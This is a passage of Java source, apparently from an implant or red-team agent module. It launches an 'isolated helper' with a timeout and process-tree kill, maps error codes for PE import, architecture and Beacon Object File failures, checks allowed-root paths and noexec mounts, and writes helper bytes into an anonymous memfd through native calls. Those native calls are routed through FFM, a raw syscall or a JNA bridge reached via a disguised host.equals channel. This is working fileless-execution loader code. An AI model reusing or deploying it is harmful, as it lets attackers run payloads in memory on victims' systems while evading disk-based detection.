            try { stdin.close(); } catch (Throwable ignored) {}
        }

        long remWait = deadline - System.currentTimeMillis();
        if (remWait > 0L) {
            try {
                tWait.join(remWait);
            } catch (InterruptedException ie) {
                Thread.currentThread().interrupt();
            }
        } else if (!waiter.waitDone) {
            try {
                tWait.join(1L);
            } catch (InterruptedException ie) {
                Thread.currentThread().interrupt();
            }
        }
        watchdog.cancelWatchdog();

        boolean timedOut = !waiter.waitDone || watchdog.watchdogFired;
        int exitCode = -1;
        if (timedOut) {
            killProcessTree(proc);
            try { tWait.join(500L); } catch (Throwable ignored) {}
        } else {
            exitCode = waiter.waitExitCode;
        }
        try { tOut.join(500L); } catch (Throwable ignored) {}
        try { tErr.join(500L); } catch (Throwable ignored) {}

        String stdoutStr = bytesToUtf8(stdoutBuf.toByteArray());
        String stderrStr = bytesToUtf8(stderrBuf.toByteArray());
        boolean isWin = "windows".equals(normalizeOs(System.getProperty("os.name", "")));
        boolean isProtocolExit = (exitCode >= 64 && exitCode <= 70);
        boolean crashed;
        if (timedOut || isProtocolExit) {
            crashed = false;
        } else if (isWin) {
            crashed = (exitCode < 0);
        } else {
            crashed = (exitCode < 0 || exitCode >= 128);
        }

        out.put("exit_code", String.valueOf(exitCode));
        out.put("stdout", stdoutStr);
        out.put("stderr", stderrStr);
        out.put("truncated", sharedTrunc[0] ? "1" : "0");
        out.put("timed_out", timedOut ? "1" : "0");
        out.put("crashed", crashed ? "1" : "0");
        out.put("output_bytes", String.valueOf(stdoutBuf.size() + stderrBuf.size()));

        if (timedOut) {
            setErr(out, "execution_timeout", "isolated helper timed out after " + timeoutMs + " ms and was terminated");
            return;
        }

        String[] parsedErr = scanHelperErrorLine(stderrStr);
        if (parsedErr != null) {
            setErr(out, parsedErr[0], parsedErr[1]);
            return;
        }
        if (isProtocolExit) {
            String mapped = mapProtocolExitCode(exitCode);
            String msg = stderrStr.trim().length() > 0 ? stderrStr.trim() : ("helper exited with protocol error code " + exitCode);
            setErr(out, mapped, msg);
            return;
        }
        out.put("ok", "1");
    }

    private static String[] scanHelperErrorLine(String stderrStr) {
        if (stderrStr == null || stderrStr.indexOf("HLP_ERR:") < 0) return null;
        String[] lines = stderrStr.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String ln = lines[i].trim();
            int pos = ln.indexOf("HLP_ERR:");
            if (pos < 0) continue;
            String rest = ln.substring(pos + 8);
            int c1 = rest.indexOf(':');
            if (c1 > 0) {
                String ec = rest.substring(0, c1).trim();
                String em = rest.substring(c1 + 1).trim();
                if (ec.length() > 0) {
                    return new String[]{ec, em.length() > 0 ? em : ec};
                }
            } else if (rest.trim().length() > 0) {
                String ec = rest.trim();
                return new String[]{ec, ec};
            }
        }
        return null;
    }

    private static String mapProtocolExitCode(int exitCode) {
        if (exitCode == 64) return "unsupported_platform";
        if (exitCode == 65) return "bad_frame";
        if (exitCode == 66) return "invalid_payload";
        if (exitCode == 67) return "mem_protect";
        if (exitCode == 68) return "pe_import_failed";
        if (exitCode == 69) return "pe_arch_mismatch";
        if (exitCode == 70) return "bof_error";
        return "helper_error";
    }

    private static void killProcessTree(Process proc) {
        if (proc == null) return;
        try {
            if (!"windows".equals(normalizeOs(System.getProperty("os.name", "")))) {
                long pid = extractUnixPid(proc);
                if (pid > 1L) {
                    try {
                        Process kp = Runtime.getRuntime().exec(new String[]{"kill", "-KILL", "--", "-" + pid});
                        kp.waitFor();
                    } catch (Throwable ignored) {}
                }
            }
        } catch (Throwable ignored) {}
        boolean forced = false;
        try {
            Method df = Process.class.getMethod("destroyForcibly", new Class[0]);
            df.invoke(proc, new Object[0]);
            forced = true;
        } catch (Throwable ignored) {}
        if (!forced) {
            try { proc.destroy(); } catch (Throwable ignored) {}
        }
        try { proc.getOutputStream().close(); } catch (Throwable ignored) {}
        try { proc.getInputStream().close(); } catch (Throwable ignored) {}
        try { proc.getErrorStream().close(); } catch (Throwable ignored) {}
    }

    private static long extractUnixPid(Process proc) {
        if (proc == null) return -1L;
        try {
            Method m = Process.class.getMethod("pid", new Class[0]);
            Object v = m.invoke(proc, new Object[0]);
            if (v instanceof Number) return ((Number) v).longValue();
        } catch (Throwable ignored) {}
        try {
            Field f = proc.getClass().getDeclaredField("pid");
            f.setAccessible(true);
            Object v = f.get(proc);
            if (v instanceof Number) return ((Number) v).longValue();
        } catch (Throwable ignored) {}
        return -1L;
    }

    // ==================== Canonical Path & Allowed Roots Helpers ====================

    private static File selectAllowedRootStaging(String allowedRootsRaw) {
        if (!hasAllowedRoots(allowedRootsRaw)) return null;
        List candidates = new ArrayList();
        String[] lines = allowedRootsRaw.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String line = lines[i].trim();
            if (line.length() == 0) continue;
            String canon = canonicalizePath(line);
            if (canon != null) {
                candidates.add(new File(canon));
            }
        }
        for (int i = 0; i < candidates.size(); i++) {
            File f = (File) candidates.get(i);
            if (f.isDirectory() && probeWritable(f)) return f;
        }
        if (!candidates.isEmpty()) return (File) candidates.get(0);
        return null;
    }

    private static String extractAllowedRoots(Map args) {
        if (args == null) return "";
        Object v = args.get("allowed_roots");
        if (v == null) return "";
        if (v instanceof List) {
            List l = (List) v;
            StringBuffer sb = new StringBuffer();
            for (int i = 0; i < l.size(); i++) {
                Object item = l.get(i);
                if (item == null) continue;
                if (sb.length() > 0) sb.append('\n');
                Object raw = item;
                if (raw instanceof byte[]) {
                    sb.append(bytesToUtf8((byte[]) raw));
                } else {
                    sb.append(String.valueOf(raw));
                }
            }
            return sb.toString();
        }
        if (v instanceof byte[]) return bytesToUtf8((byte[]) v);
        return String.valueOf(v);
    }

    private static boolean hasAllowedRoots(String allowedRootsRaw) {
        if (allowedRootsRaw == null) return false;
        String[] lines = allowedRootsRaw.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            if (lines[i].trim().length() > 0) return true;
        }
        return false;
    }

    private static boolean isExplicitAbsolutePath(String p) {
        if (p == null) return false;
        String s = p.trim();
        if (s.length() == 0) return false;
        if (s.startsWith("/") || s.startsWith("\\\\")) return true;
        if (s.length() >= 3 && Character.isLetter(s.charAt(0)) && s.charAt(1) == ':'
                && (s.charAt(2) == '\\' || s.charAt(2) == '/')) {
            return true;
        }
        return new File(s).isAbsolute();
    }

    private static boolean nioIsSymbolicLink(File f) {
        if (NIO_FILE_TO_PATH != null && NIO_FILES_IS_SYMLINK != null && f != null) {
            try {
                Object p = NIO_FILE_TO_PATH.invoke(f, new Object[0]);
                return Boolean.TRUE.equals(NIO_FILES_IS_SYMLINK.invoke(null, new Object[]{p}));
            } catch (Throwable ignored) {}
        }
        return false;
    }

    private static String tryRealOrCanonicalExisting(File f) {
        if (f == null) return null;
        if (NIO_FILE_TO_PATH != null && NIO_PATH_TO_REAL != null) {
            try {
                Object p = NIO_FILE_TO_PATH.invoke(f, new Object[0]);
                Object real = NIO_PATH_TO_REAL.invoke(p, new Object[]{NIO_EMPTY_LINK_OPTS});
                if (real != null) return real.toString();
            } catch (Throwable ignored) {
                return null;
            }
        }
        if (!f.exists()) return null;
        try {
            return f.getCanonicalPath();
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static String joinAndCanonicalizeTail(String baseReal, List tail) {
        File reb = new File(baseReal);
        for (int i = 0; i < tail.size(); i++) {
            reb = new File(reb, (String) tail.get(i));
        }
        try {
            return reb.getCanonicalPath();
        } catch (Throwable t) {
            return null;
        }
    }

    private static String canonicalizePath(String rawPath) {
        if (rawPath == null) return null;
        String trimmed = rawPath.trim();
        if (trimmed.length() == 0 || trimmed.indexOf('\0') >= 0) return null;
        File f = new File(trimmed).getAbsoluteFile();
        String direct = tryRealOrCanonicalExisting(f);
        if (direct != null) return trimTrailingPathSep(direct);
        if (nioIsSymbolicLink(f)) return null;
        List tail = new ArrayList();
        File cur = f;
        while (true) {
            String name = cur.getName();
            File parent = cur.getParentFile();
            if (parent == null) {
                try {
                    return trimTrailingPathSep(f.getCanonicalPath());
                } catch (Throwable t) {
                    return null;
                }
            }
            if (name != null && name.length() > 0) {
                tail.add(0, name);
            }
            cur = parent;
            String ancReal = tryRealOrCanonicalExisting(cur);
            if (ancReal != null) {
                String joined = joinAndCanonicalizeTail(ancReal, tail);
                return joined != null ? trimTrailingPathSep(joined) : null;
            }
            if (nioIsSymbolicLink(cur)) {
                return null;
            }
        }
    }

    private static String trimTrailingPathSep(String p) {
        if (p == null || p.length() == 0) return p;
        while (p.length() > 1 && (p.endsWith("/") || p.endsWith("\\"))) {
            if (p.length() == 3 && Character.isLetter(p.charAt(0)) && p.charAt(1) == ':') {
                break;
            }
            if (p.length() == 2 && p.charAt(0) == '\\' && p.charAt(1) == '\\') {
                break;
            }
            p = p.substring(0, p.length() - 1);
        }
        return p;
    }

    private static boolean pathWithinRoot(String canonTarget, String canonRoot) {
        if (canonTarget == null || canonRoot == null || canonTarget.length() == 0 || canonRoot.length() == 0) {
            return false;
        }
        String t = trimTrailingPathSep(canonTarget);
        String r = trimTrailingPathSep(canonRoot);
        boolean isWin = (File.separatorChar == '\\');
        String cmpT = isWin ? t.toLowerCase(Locale.ENGLISH) : t;
        String cmpR = isWin ? r.toLowerCase(Locale.ENGLISH) : r;
        if (cmpT.equals(cmpR)) return true;
        String prefix = (cmpR.endsWith("/") || cmpR.endsWith("\\")) ? cmpR : (cmpR + File.separator);
        return cmpT.startsWith(prefix);
    }

    private static String canonicalizeWithinAllowedRoots(String rawPath, String allowedRootsRaw) {
        if (rawPath == null) return null;
        if (hasAllowedRoots(allowedRootsRaw) && !isExplicitAbsolutePath(rawPath)) {
            return null;
        }
        String canonTarget = canonicalizePath(rawPath);
        if (canonTarget == null) return null;
        if (!hasAllowedRoots(allowedRootsRaw)) return canonTarget;
        String[] lines = allowedRootsRaw.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String line = lines[i].trim();
            if (line.length() == 0) continue;
            String canonRoot = canonicalizePath(line);
            if (canonRoot == null) continue;
            if (pathWithinRoot(canonTarget, canonRoot)) {
                return canonTarget;
            }
        }
        return null;
    }

    // ==================== Utilities ====================

    private static String normalizeOs(String raw) {
        String s = raw == null ? "" : raw.trim().toLowerCase();
        if (s.indexOf("mac") >= 0 || s.indexOf("darwin") >= 0 || s.indexOf("os x") >= 0) return "darwin";
        if (s.indexOf("win") >= 0) return "windows";
        if (s.indexOf("linux") >= 0) return "linux";
        return s;
    }

    private static String normalizeArch(String raw) {
        String s = raw == null ? "" : raw.trim().toLowerCase();
        if ("amd64".equals(s) || "x86_64".equals(s) || "x64".equals(s)) return "x86_64";
        if ("aarch64".equals(s) || "arm64".equals(s)) return "aarch64";
        if ("x86".equals(s) || "i386".equals(s) || "i486".equals(s) || "i586".equals(s) || "i686".equals(s)) return "x86";
        return s;
    }

    private static String detectBits(String osArch) {
        String model = System.getProperty("sun.arch.data.model", "").trim();
        if ("32".equals(model) || "64".equals(model)) return model;
        String lower = osArch == null ? "" : osArch.toLowerCase();
        if (lower.indexOf("64") >= 0) return "64";
        return "32";
    }

    private static boolean probeWritable(File dir) {
        if (dir == null || !dir.isDirectory()) return false;
        File p = null;
        try {
            p = File.createTempFile(".hlp-tmp-", ".tmp", dir);
            FileOutputStream fos = new FileOutputStream(p);
            fos.write(1);
            fos.close();
            return true;
        } catch (Throwable t) {
            return false;
        } finally {
            if (p != null) p.delete();
        }
    }

    private static boolean isLinuxNoExec(File dir) {
        if (dir == null) return false;
        String os = System.getProperty("os.name", "").toLowerCase();
        if (os.indexOf("linux") < 0) return false;
        String target = canonicalizePath(dir.getPath());
        if (target == null) target = dir.getAbsolutePath();
        File f = new File("/proc/self/mountinfo");
        boolean mi = true;
        if (!f.isFile() || !f.canRead()) { f = new File("/proc/mounts"); mi = false; }
        if (!f.isFile() || !f.canRead()) return false;
        BufferedReader br = null;
        int bestLen = -1;
        boolean bestNoExec = false;
        try {
            br = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
            String line;
            while ((line = br.readLine()) != null) {
                String mp = null;
                String opts = null;
                if (mi) {
                    String[] parts = line.split(" ");
                    if (parts.length >= 6) {
                        mp = unescapeMountPath(parts[4]);
                        opts = parts[5];
                        int sep = line.indexOf(" - ");
                        if (sep > 0) {
                            String[] after = line.substring(sep + 3).split(" ");
                            if (after.length >= 3) opts = opts + "," + after[2];
                        }
                    }
                } else {
                    String[] parts = line.split(" ");
                    if (parts.length >= 4) {
                        mp = unescapeMountPath(parts[1]);
                        opts = parts[3];
                    }
                }
                if (mp == null || opts == null) continue;
                boolean match = "/".equals(mp) ? target.startsWith("/") : (target.equals(mp) || target.startsWith(mp + "/"));
                if (match && mp.length() > bestLen) {
                    bestLen = mp.length();
                    bestNoExec = hasNoExecOption(opts);
                }
            }
        } catch (Throwable ignored) {
        } finally {
            if (br != null) { try { br.close(); } catch (Throwable ignored) {} }
        }
        return bestNoExec;
    }

    private static boolean hasNoExecOption(String opts) {
        if (opts == null) return false;
        String[] tokens = opts.split(",");
        for (int i = 0; i < tokens.length; i++) {
            if ("noexec".equals(tokens[i].trim())) return true;
        }
        return false;
    }

    private static String unescapeMountPath(String raw) {
        if (raw == null) return "";
        if (raw.indexOf('\\') < 0) return raw;
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < raw.length(); i++) {
            char c = raw.charAt(i);
            if (c == '\\' && i + 3 < raw.length()) {
                try {
                    sb.append((char) Integer.parseInt(raw.substring(i + 1, i + 4), 8));
                    i += 3;
                    continue;
                } catch (Throwable ignored) {}
            }
            sb.append(c);
        }
        return sb.toString();
    }

    private static void deleteRecursive(File f) {
        if (f == null || !f.exists()) return;
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) {
                for (int i = 0; i < kids.length; i++) deleteRecursive(kids[i]);
            }
        }
        if (!f.delete()) {
            try { f.deleteOnExit(); } catch (Throwable ignored) {}
        }
    }

    private int createHelperMemfd(byte[] data) {
        if (data == null || data.length == 0) return -1;
        Object host = hostRef;
        if (host != null) {
            try {
                Map ffmArgs = new LinkedHashMap();
                ffmArgs.put("tool_id", "ffm");
                ffmArgs.put("tool_action", "create_memfd");
                Map callArgs = new LinkedHashMap();
                callArgs.put("bytes", data);
                callArgs.put("name", "rt-helper");
                callArgs.put("cloexec", "0");
                ffmArgs.put("call_args", callArgs);
                Map ffmOut = new LinkedHashMap();
                if (host.equals(new Object[]{"tools", "invoke", ffmArgs, ffmOut}) && "1".equals(argString(ffmOut, "ok", "0"))) {
                    int fd = parseInt(argString(ffmOut, "fd", "-1"), -1);
                    if (fd >= 0) return fd;
                }
            } catch (Throwable ignored) {}
        }
        int ffmFd = createMemfdViaFfm(data);
        if (ffmFd >= 0) return ffmFd;
        if (host != null) {
            return createMemfdViaJnaTool(host, data);
        }
        return -1;
    }

    private void closeNativeFdSafe(int fd) {
        if (fd < 0) return;
        Object host = hostRef;
        if (host != null) {
            try {
                Map ffmArgs = new LinkedHashMap();
                ffmArgs.put("tool_id", "ffm");
                ffmArgs.put("tool_action", "close_fd");
                Map callArgs = new LinkedHashMap();
                callArgs.put("fd", String.valueOf(fd));
                ffmArgs.put("call_args", callArgs);
                Map ffmOut = new LinkedHashMap();
                if (host.equals(new Object[]{"tools", "invoke", ffmArgs, ffmOut}) && "1".equals(argString(ffmOut, "ok", "0"))) {
                    return;
                }
            } catch (Throwable ignored) {}
        }
        if (closeFdViaFfm(fd)) return;
        if (host != null) {
            closeFdViaJnaTool(host, fd);
        }
    }

    private static boolean isFfmNativeAccessAvailable() {
        try {
            String ver = System.getProperty("java.specification.version", "");
            if (ver.startsWith("1.")) ver = ver.substring(2);
            int dot = ver.indexOf('.');
            if (dot > 0) ver = ver.substring(0, dot);
            if (parseInt(ver, 8) < 22) return false;
            Class linkerCls = Class.forName("java.lang.foreign.Linker");
            linkerCls.getMethod("nativeLinker", new Class[0]).invoke(null, new Object[0]);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static int createMemfdViaFfm(byte[] data) {
        if (!isFfmNativeAccessAvailable()) return -1;
        Object arena = null;
        try {
            Class linkerCls = Class.forName("java.lang.foreign.Linker");
            Class slCls = Class.forName("java.lang.foreign.SymbolLookup");
            Class fdCls = Class.forName("java.lang.foreign.FunctionDescriptor");
            Class vlCls = Class.forName("java.lang.foreign.ValueLayout");
            Class mlCls = Class.forName("java.lang.foreign.MemoryLayout");
            Class msCls = Class.forName("java.lang.foreign.MemorySegment");
            Class arenaCls = Class.forName("java.lang.foreign.Arena");
            Class allocCls = Class.forName("java.lang.foreign.SegmentAllocator");
            Class optCls = Class.forName("java.lang.foreign.Linker$Option");
            Class mhCls = Class.forName("java.lang.invoke.MethodHandle");
            Class optOptCls = Class.forName("java.util.Optional");
            Class ofByteCls = Class.forName("java.lang.foreign.ValueLayout$OfByte");

            Object linker = linkerCls.getMethod("nativeLinker", new Class[0]).invoke(null, new Object[0]);
            Object defLookup = linkerCls.getMethod("defaultLookup", new Class[0]).invoke(linker, new Object[0]);
            Method findM = slCls.getMethod("find", new Class[]{String.class});
            Method isPres = optOptCls.getMethod("isPresent", new Class[0]);
            Method getM = optOptCls.getMethod("get", new Class[0]);
            Object emptyOpts = Array.newInstance(optCls, 0);
            Method downcallM = linkerCls.getMethod("downcallHandle", new Class[]{msCls, fdCls, emptyOpts.getClass()});
            Method invokeM = mhCls.getMethod("invokeWithArguments", new Class[]{Object[].class});

            Object ptrLayout = vlCls.getField("ADDRESS").get(null);
            Object i32Layout = vlCls.getField("JAVA_INT").get(null);
            Object i64Layout = vlCls.getField("JAVA_LONG").get(null);
            Object byteLayout = vlCls.getField("JAVA_BYTE").get(null);

            arena = arenaCls.getMethod("ofConfined", new Class[0]).invoke(null, new Object[0]);
            Object nameSeg = allocCls.getMethod("allocateFrom", new Class[]{String.class}).invoke(arena, new Object[]{"rt-helper"});
            int fd = -1;
            Object memfdOpt = findM.invoke(defLookup, new Object[]{"memfd_create"});
            if (Boolean.TRUE.equals(isPres.invoke(memfdOpt, new Object[0]))) {
                Object[] argL = (Object[]) Array.newInstance(mlCls, 2);
                argL[0] = ptrLayout;
                argL[1] = i32Layout;
                Object desc = fdCls.getMethod("of", new Class[]{mlCls, argL.getClass()}).invoke(null, new Object[]{i32Layout, argL});
                Object mh = downcallM.invoke(linker, new Object[]{getM.invoke(memfdOpt, new Object[0]), desc, emptyOpts});
                fd = ((Number) invokeM.invoke(mh, new Object[]{new Object[]{nameSeg, new Integer(0)}})).intValue();
            } else {
                Object sysOpt = findM.invoke(defLookup, new Object[]{"syscall"});
                if (!Boolean.TRUE.equals(isPres.invoke(sysOpt, new Object[0]))) return -1;
                long nr = memfdSyscallNr();
                if (nr < 0L) return -1;
                Object[] argL = (Object[]) Array.newInstance(mlCls, 3);
                argL[0] = i64Layout;
                argL[1] = ptrLayout;
                argL[2] = i32Layout;
                Object desc = fdCls.getMethod("of", new Class[]{mlCls, argL.getClass()}).invoke(null, new Object[]{i32Layout, argL});
                Object mh = downcallM.invoke(linker, new Object[]{getM.invoke(sysOpt, new Object[0]), desc, emptyOpts});
                fd = ((Number) invokeM.invoke(mh, new Object[]{new Object[]{new Long(nr), nameSeg, new Integer(0)}})).intValue();
            }
            if (fd < 0) return -1;

            Object writeOpt = findM.invoke(defLookup, new Object[]{"write"});
            if (!Boolean.TRUE.equals(isPres.invoke(writeOpt, new Object[0]))) {
                closeFdViaFfm(fd);
                return -1;
            }
            Object[] wArgL = (Object[]) Array.newInstance(mlCls, 3);
            wArgL[0] = i32Layout;
            wArgL[1] = ptrLayout;
            wArgL[2] = i64Layout;
            Object wDesc = fdCls.getMethod("of", new Class[]{mlCls, wArgL.getClass()}).invoke(null, new Object[]{i64Layout, wArgL});
            Object wMh = downcallM.invoke(linker, new Object[]{getM.invoke(writeOpt, new Object[0]), wDesc, emptyOpts});
            Object bufSeg = allocCls.getMethod("allocateFrom", new Class[]{ofByteCls, byte[].class}).invoke(arena, new Object[]{byteLayout, data});
            Method sliceM = msCls.getMethod("asSlice", new Class[]{Long.TYPE, Long.TYPE});
            int off = 0;
            while (off < data.length) {
                int rem = data.length - off;
                Object chunk = off == 0 ? bufSeg : sliceM.invoke(bufSeg, new Object[]{new Long((long) off), new Long((long) rem)});
                long n = ((Number) invokeM.invoke(wMh, new Object[]{new Object[]{new Integer(fd), chunk, new Long((long) rem)}})).longValue();
                if (n <= 0L) {
                    closeFdViaFfm(fd);
                    return -1;
                }
                off += (int) n;
            }
            return fd;
        } catch (Throwable ignored) {
            return -1;
        } finally {
            if (arena != null) {
                try { Class.forName("java.lang.foreign.Arena").getMethod("close", new Class[0]).invoke(arena, new Object[0]); } catch (Throwable ignored) {}
            }
        }
    }

    private static boolean closeFdViaFfm(int fd) {
        if (!isFfmNativeAccessAvailable()) return false;
        try {
            Class linkerCls = Class.forName("java.lang.foreign.Linker");
            Class slCls = Class.forName("java.lang.foreign.SymbolLookup");
            Class fdCls = Class.forName("java.lang.foreign.FunctionDescriptor");
            Class vlCls = Class.forName("java.lang.foreign.ValueLayout");
            Class mlCls = Class.forName("java.lang.foreign.MemoryLayout");
            Class msCls = Class.forName("java.lang.foreign.MemorySegment");
            Class optCls = Class.forName("java.lang.foreign.Linker$Option");
            Class mhCls = Class.forName("java.lang.invoke.MethodHandle");
            Class optOptCls = Class.forName("java.util.Optional");

            Object linker = linkerCls.getMethod("nativeLinker", new Class[0]).invoke(null, new Object[0]);
            Object defLookup = linkerCls.getMethod("defaultLookup", new Class[0]).invoke(linker, new Object[0]);
            Object closeOpt = slCls.getMethod("find", new Class[]{String.class}).invoke(defLookup, new Object[]{"close"});
            if (!Boolean.TRUE.equals(optOptCls.getMethod("isPresent", new Class[0]).invoke(closeOpt, new Object[0]))) return false;
            Object emptyOpts = Array.newInstance(optCls, 0);
            Object i32Layout = vlCls.getField("JAVA_INT").get(null);
            Object[] argL = (Object[]) Array.newInstance(mlCls, 1);
            argL[0] = i32Layout;
            Object desc = fdCls.getMethod("of", new Class[]{mlCls, argL.getClass()}).invoke(null, new Object[]{i32Layout, argL});
            Object mh = linkerCls.getMethod("downcallHandle", new Class[]{msCls, fdCls, emptyOpts.getClass()})
                    .invoke(linker, new Object[]{optOptCls.getMethod("get", new Class[0]).invoke(closeOpt, new Object[0]), desc, emptyOpts});
            mhCls.getMethod("invokeWithArguments", new Class[]{Object[].class}).invoke(mh, new Object[]{new Object[]{new Integer(fd)}});
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static int createMemfdViaJnaTool(Object host, byte[] data) {
        String libId = null;
        String memId = null;
        try {
            Map hasArgs = new LinkedHashMap();
            hasArgs.put("tool_id", "jna");
            Map hasOut = new LinkedHashMap();
            if (!host.equals(new Object[]{"tools", "has", hasArgs, hasOut}) || !"1".equals(argString(hasOut, "available", "0"))) {
                return -1;
            }
            Map libArgs = new LinkedHashMap();
            libArgs.put("tool_id", "jna");
            libArgs.put("tool_action", "load_library");
            Map lc = new LinkedHashMap();
            lc.put("library", "c");
            libArgs.put("call_args", lc);
            Map libOut = new LinkedHashMap();
            if (!host.equals(new Object[]{"tools", "invoke", libArgs, libOut}) || !"1".equals(argString(libOut, "ok", "0"))) {
                return -1;
            }
            libId = argString(libOut, "lib_id", "");

            Map mfArgs = new LinkedHashMap();
            mfArgs.put("tool_id", "jna");
            mfArgs.put("tool_action", "get_function");
            Map mfc = new LinkedHashMap();
            mfc.put("lib_id", libId);
            mfc.put("symbol", "memfd_create");
            mfArgs.put("call_args", mfc);
            Map mfOut = new LinkedHashMap();
            int fd = -1;
            if (host.equals(new Object[]{"tools", "invoke", mfArgs, mfOut}) && "1".equals(argString(mfOut, "ok", "0"))) {
                String fnId = argString(mfOut, "fn_id", "");
                List nArgs = new ArrayList();
                Map a0 = new LinkedHashMap(); a0.put("type", "string"); a0.put("value", "rt-helper"); nArgs.add(a0);
                Map a1 = new LinkedHashMap(); a1.put("type", "int32"); a1.put("value", "0"); nArgs.add(a1);
                Map inv = new LinkedHashMap();
                inv.put("tool_id", "jna");
                inv.put("tool_action", "invoke");
                Map ic = new LinkedHashMap();
                ic.put("fn_id", fnId);
                ic.put("return_type", "int32");
                ic.put("native_args", nArgs);
                inv.put("call_args", ic);
                Map iOut = new LinkedHashMap();
                if (host.equals(new Object[]{"tools", "invoke", inv, iOut}) && "1".equals(argString(iOut, "ok", "0"))) {
                    fd = parseInt(argString(iOut, "result", "-1"), -1);
                }
            }
            if (fd < 0) return -1;

            Map wrFnArgs = new LinkedHashMap();
            wrFnArgs.put("tool_id", "jna");
            wrFnArgs.put("tool_action", "get_function");
            Map wfc = new LinkedHashMap();
            wfc.put("lib_id", libId);
            wfc.put("symbol", "write");
            wrFnArgs.put("call_args", wfc);
            Map wrFnOut = new LinkedHashMap();
            if (!host.equals(new Object[]{"tools", "invoke", wrFnArgs, wrFnOut}) || !"1".equals(argString(wrFnOut, "ok", "0"))) {
                closeFdViaJnaTool(host, fd);
                return -1;
            }
            String wrFnId = argString(wrFnOut, "fn_id", "");

            Map allocArgs = new LinkedHashMap();
            allocArgs.put("tool_id", "jna");
            allocArgs.put("tool_action", "alloc");
            Map ac = new LinkedHashMap();
            ac.put("size", String.valueOf(data.length));
            allocArgs.put("call_args", ac);
            Map allocOut = new LinkedHashMap();
            if (!host.equals(new Object[]{"tools", "invoke", allocArgs, allocOut}) || !"1".equals(argString(allocOut, "ok", "0"))) {
                closeFdViaJnaTool(host, fd);
                return -1;
            }
            memId = argString(allocOut, "mem_id", "");

            Map wmArgs = new LinkedHashMap();
            wmArgs.put("tool_id", "jna");
            wmArgs.put("tool_action", "write_memory");
            Map wmc = new LinkedHashMap();
            wmc.put("mem_id", memId);
            wmc.put("offset", "0");
            wmc.put("data", data);
            wmArgs.put("call_args", wmc);
            Map wmOut = new LinkedHashMap();
            if (!host.equals(new Object[]{"tools", "invoke", wmArgs, wmOut}) || !"1".equals(argString(wmOut, "ok", "0"))) {
                closeFdViaJnaTool(host, fd);
                return -1;
            }

            List nArgs = new ArrayList();
            Map a0 = new LinkedHashMap(); a0.put("type", "int32"); a0.put("value", String.valueOf(fd)); nArgs.add(a0);
            Map a1 = new LinkedHashMap(); a1.put("type", "pointer"); a1.put("value", memId); nArgs.add(a1);
            Map a2 = new LinkedHashMap(); a2.put("type", "int64"); a2.put("value", String.valueOf(data.length)); nArgs.add(a2);
            Map inv = new LinkedHashMap();
            inv.put("tool_id", "jna");
            inv.put("tool_action", "invoke");
            Map ic = new LinkedHashMap();
            ic.put("fn_id", wrFnId);
            ic.put("return_type", "int64");
            ic.put("native_args", nArgs);
            inv.put("call_args", ic);
            Map iOut = new LinkedHashMap();
            if (!host.equals(new Object[]{"tools", "invoke", inv, iOut}) || !"1".equals(argString(iOut, "ok", "0"))) {
                closeFdViaJnaTool(host, fd);
                return -1;
            }
            long written = -1L;
            try { written = Long.parseLong(argString(iOut, "result", "-1").trim()); } catch (Throwable ignored) {}
            if (written != (long) data.length) {
                closeFdViaJnaTool(host, fd);
                return -1;
            }
            return fd;
        } catch (Throwable ignored) {
            return -1;
        } finally {
            if (memId != null && memId.length() > 0) {
                try {
                    Map fr = new LinkedHashMap(); fr.put("tool_id", "jna"); fr.put("tool_action", "free");
                    Map fc = new LinkedHashMap(); fc.put("mem_id", memId); fr.put("call_args", fc);
                    host.equals(new Object[]{"tools", "invoke", fr, new LinkedHashMap()});
                } catch (Throwable ignored) {}
            }
            if (libId != null && libId.length() > 0) {
                try {
                    Map rl = new LinkedHashMap(); rl.put("tool_id", "jna"); rl.put("tool_action", "release_library");
                    Map rc = new LinkedHashMap(); rc.put("lib_id", libId); rl.put("call_args", rc);
                    host.equals(new Object[]{"tools", "invoke", rl, new LinkedHashMap()});
                } catch (Throwable ignored) {}
            }
        }
    }

    private static void closeFdViaJnaTool(Object host, int fd) {
        String libId = null;
        try {
            Map libArgs = new LinkedHashMap();
            libArgs.put("tool_id", "jna");
            libArgs.put("tool_action", "load_library");
            Map lc = new LinkedHashMap(); lc.put("library", "c"); libArgs.put("call_args", lc);
            Map libOut = new LinkedHashMap();
            if (!host.equals(new Object[]{"tools", "invoke", libArgs, libOut}) || !"1".equals(argString(libOut, "ok", "0"))) return;
            libId = argString(libOut, "lib_id", "");
            Map fnArgs = new LinkedHashMap();
            fnArgs.put("tool_id", "jna"); fnArgs.put("tool_action", "get_function");
            Map fc = new LinkedHashMap(); fc.put("lib_id", libId); fc.put("symbol", "close"); fnArgs.put("call_args", fc);
            Map fnOut = new LinkedHashMap();
            if (!host.equals(new Object[]{"tools", "invoke", fnArgs, fnOut}) || !"1".equals(argString(fnOut, "ok", "0"))) return;
            String fnId = argString(fnOut, "fn_id", "");
            List nArgs = new ArrayList();
            Map a0 = new LinkedHashMap(); a0.put("type", "int32"); a0.put("value", String.valueOf(fd)); nArgs.add(a0);
            Map inv = new LinkedHashMap();
            inv.put("tool_id", "jna"); inv.put("tool_action", "invoke");
            Map ic = new LinkedHashMap(); ic.put("fn_id", fnId); ic.put("return_type", "int32"); ic.put("native_args", nArgs);
            inv.put("call_args", ic);
            host.equals(new Object[]{"tools", "invoke", inv, new LinkedHashMap()});
        } catch (Throwable ignored) {
        } finally {
            if (libId != null && libId.length() > 0) {
                try {
                    Map rl = new LinkedHashMap(); rl.put("tool_id", "jna"); rl.put("tool_action", "release_library");
                    Map rc = new LinkedHashMap(); rc.put("lib_id", libId); rl.put("call_args", rc);
                    host.equals(new Object[]{"tools", "invoke", rl, new LinkedHashMap()});
                } catch (Throwable ignored) {}
            }
        }
    }

    private static long memfdSyscallNr() {
        String arch = normalizeArch(System.getProperty("os.arch", ""));
        if ("x86_64".equals(arch)) return 319L;
        if ("aarch64".equals(arch)) return 279L;
        if ("x86".equals(arch)) return 356L;
        return -1L;
    }

